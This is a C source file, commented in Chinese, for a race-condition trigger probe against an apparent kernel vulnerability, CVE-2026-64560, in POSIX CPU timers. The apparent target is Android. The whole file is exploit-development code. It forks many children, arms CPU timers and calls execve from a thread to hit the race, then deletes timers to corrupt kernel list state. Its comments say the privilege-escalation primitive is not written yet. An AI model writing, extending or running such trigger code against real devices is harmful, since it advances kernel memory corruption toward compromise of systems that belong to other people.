/* cve_2026_64560_race.c —— CVE-2026-64560 纯触发探针 v4（调试版，不写原语）
 *
 * v4 目标（对应文档 §8 的第 1~3 步）：
 *   1) 子进程里打印 timer_create / pthread_create 的返回值；
 *   2) helper 每一步都打印，并用 env 开关分别关掉 timer_gettime / 兜底扫描，
 *      用来二分定位 v3 里那个 segfault；
 *   3) 新增 --selftest：在**同一个进程内** create 一个定时器拿到真实 handle，
 *      再走一遍 helper 的调用序列（不 exec），验证调用本身没问题。
 *
 * 注意：execve 现在传 `environ`，这样 `DELAY_US` / `GETTIME` / `SWEEP` 等 env
 *       才能被 exec 后的映像读到。
 *
 * 用法：
 *   ./cve_64560 --selftest                  # 真实 handle，不 exec
 *   ./cve_64560 --helper 123 0              # 非法 handle（定位 segfault）
 *   ./cve_64560 --helper <真实handle> 0      # 真实 handle（从 --selftest 输出里抄）
 *   ROUNDS=200 CHILDREN=8 DELAY_US=5000 ./cve_64560
 */
#define _GNU_SOURCE
#include <errno.h>
#include <pthread.h>
#include <signal.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <time.h>
#include <unistd.h>
#include <sys/wait.h>

extern char **environ;
static char g_self[256];

static void burn_cpu_ms(int ms) {
    struct timespec t0, t;
    clock_gettime(CLOCK_MONOTONIC, &t0);
    for (;;) {
        clock_gettime(CLOCK_MONOTONIC, &t);
        long el = (t.tv_sec - t0.tv_sec) * 1000 + (t.tv_nsec - t0.tv_nsec) / 1000000;
        if (el >= ms) break;
        __asm__ volatile("yield" ::: "memory");
    }
}

static int env_on(const char *k, int dflt) {
    const char *v = getenv(k);
    if (!v) return dflt;
    return atoi(v);
}

/* 复用：对给定 handle 走 helper 的调用序列 */
static int helper_body(unsigned long handle, int delay_us, const char *tag) {
    struct itimerspec probe;
    memset(&probe, 0, sizeof(probe));

    fprintf(stderr, "[64560][%s] enter handle=%lu delay=%dus handle_ops=%d\n",
            tag, handle, delay_us, env_on("HANDLE_OPS", 0));
    if (delay_us > 0) { usleep((useconds_t)delay_us); fprintf(stderr, "[64560][%s] slept\n", tag); }

    if (env_on("HANDLE_OPS", 0) && env_on("GETTIME", 1) && handle > 0x1000) {
        errno = 0;
        int got = timer_gettime((timer_t)handle, &probe);
        fprintf(stderr, "[64560][%s] gettime=%d errno=%d (it_value=%ld.%09ld)\n",
                tag, got, errno, (long)probe.it_value.tv_sec, (long)probe.it_value.tv_nsec);
    }

    int del = 0;
    if (env_on("HANDLE_OPS", 0)) {
        errno = 0;
        del = timer_delete((timer_t)handle);
        fprintf(stderr, "[64560][%s] delete=%d errno=%d\n", tag, del, errno);
    }

    if (del != 0 && env_on("SWEEP", 0)) {
        unsigned long base = handle >> 1;
        for (unsigned long d = 1; d <= 64; d++) {
            timer_delete((timer_t)d);
            timer_delete((timer_t)(d << 1));
            if (base) timer_delete((timer_t)(base + d));
        }
        fprintf(stderr, "[64560][%s] sweep done\n", tag);
    }

    struct sigevent sev;
    memset(&sev, 0, sizeof(sev));
    sev.sigev_notify = SIGEV_NONE;
    timer_t ts[64];
    int n = env_on("ARM_N2", 8);
    if (n > 64) n = 64;
    for (int i = 0; i < n; i++) {
        ts[i] = 0;
        if (timer_create(CLOCK_PROCESS_CPUTIME_ID, &sev, &ts[i]) == 0) {
            struct itimerspec its;
            memset(&its, 0, sizeof(its));
            its.it_value.tv_nsec = 1000;
            its.it_interval.tv_nsec = 1000;
            timer_settime(ts[i], 0, &its, NULL);
        }
    }
    for (int i = 0; i < n / 2; i++) if (ts[i]) timer_delete(ts[i]);   /* 立刻删一半：list_del 落在可能已损坏的链表上 */
    burn_cpu_ms(200);                                                 /* 逼 run_posix_cpu_timers() 遍历 */
    for (int i = n / 2; i < n; i++) if (ts[i]) timer_delete(ts[i]);
    fprintf(stderr, "[64560][%s] done\n", tag);
    return 0;
}

/* 同一个进程内 create 一个定时器，拿到真实 handle，再走一遍 helper 序列 */
static int selftest(void) {
    struct sigevent sev;
    memset(&sev, 0, sizeof(sev));
    sev.sigev_notify = SIGEV_NONE;
    timer_t t = 0;
    errno = 0;
    int r = timer_create(CLOCK_PROCESS_CPUTIME_ID, &sev, &t);
    fprintf(stderr, "[64560][selftest] timer_create=%d errno=%d handle=%lu\n",
            r, errno, (unsigned long)t);
    if (r != 0) return 1;
    struct itimerspec its;
    memset(&its, 0, sizeof(its));
    its.it_value.tv_nsec = 1000;
    timer_settime(t, 0, &its, NULL);
    return helper_body((unsigned long)t, 0, "selftest");
}

struct exec_arg { unsigned long handle; int delay_us; };

static void *exec_thread(void *arg) {
    struct exec_arg *a = (struct exec_arg *)arg;
    char hbuf[32], dbuf[32];
    snprintf(hbuf, sizeof(hbuf), "%lu", a->handle);
    snprintf(dbuf, sizeof(dbuf), "%d", a->delay_us);
    char *argv[] = { g_self, (char *)"--helper", hbuf, dbuf, NULL };
    execve(g_self, argv, environ);
    int e = errno;
    fprintf(stderr, "[64560][exec] execve failed errno=%d (%s)\n", e, strerror(e));
    _exit(111);
}

static int child_attempt(int delay_us) {
    struct sigevent sev;
    memset(&sev, 0, sizeof(sev));
    sev.sigev_notify = SIGEV_NONE;

    int arm = env_on("ARM_N", 8);
    if (arm > 64) arm = 64;
    timer_t t = 0;
    for (int i = 0; i < arm; i++) {
        timer_t x = 0;
        if (timer_create(CLOCK_PROCESS_CPUTIME_ID, &sev, &x) != 0) {
            fprintf(stderr, "[64560][child] timer_create failed errno=%d (i=%d)\n", errno, i);
            break;
        }
        struct itimerspec its;
        memset(&its, 0, sizeof(its));
        its.it_value.tv_nsec = 1000;
        its.it_interval.tv_nsec = 1000;
        timer_settime(x, 0, &its, NULL);
        if (!t) t = x;
    }
    if (!t) _exit(112);

    pthread_t th;
    struct exec_arg a = { .handle = (unsigned long)t, .delay_us = delay_us };
    int pr = pthread_create(&th, NULL, exec_thread, &a);
    fprintf(stderr, "[64560][child] handle=%lu pthread_create=%d\n", (unsigned long)t, pr);
    if (pr != 0) _exit(113);

    for (;;) pause();
}

int main(int argc, char **argv) {
    if (argc > 1 && strcmp(argv[1], "--helper") == 0) {
        unsigned long h = argc > 2 ? strtoul(argv[2], NULL, 0) : 0;
        int d = argc > 3 ? atoi(argv[3]) : 0;
        return helper_body(h, d, "helper");
    }
    if (argc > 1 && strcmp(argv[1], "--selftest") == 0) return selftest();

    ssize_t n = readlink("/proc/self/exe", g_self, sizeof(g_self) - 1);
    if (n <= 0) snprintf(g_self, sizeof(g_self), "%s", "/data/local/tmp/cve_64560");
    else g_self[n] = 0;

    int rounds   = getenv("ROUNDS")   ? atoi(getenv("ROUNDS"))   : 100;
    int children = getenv("CHILDREN") ? atoi(getenv("CHILDREN")) : 8;
    int delay_us = getenv("DELAY_US") ? atoi(getenv("DELAY_US")) : 0;

    fprintf(stderr, "[64560] self=%s rounds=%d children=%d delay_us=%d\n",
            g_self, rounds, children, delay_us);

    for (int r = 0; r < rounds; r++) {
        pid_t pids[64];
        if (children > 64) children = 64;
        for (int c = 0; c < children; c++) {
            pid_t pid = fork();
            if (pid == 0) child_attempt(delay_us);
            pids[c] = pid;
        }
        for (int c = 0; c < children; c++)
            if (pids[c] > 0) waitpid(pids[c], NULL, 0);
        if ((r % 20) == 0)
            fprintf(stderr, "[64560] round %d/%d alive\n", r, rounds);
    }
    fprintf(stderr, "[64560] done, no observable crash\n");
    return 0;
}
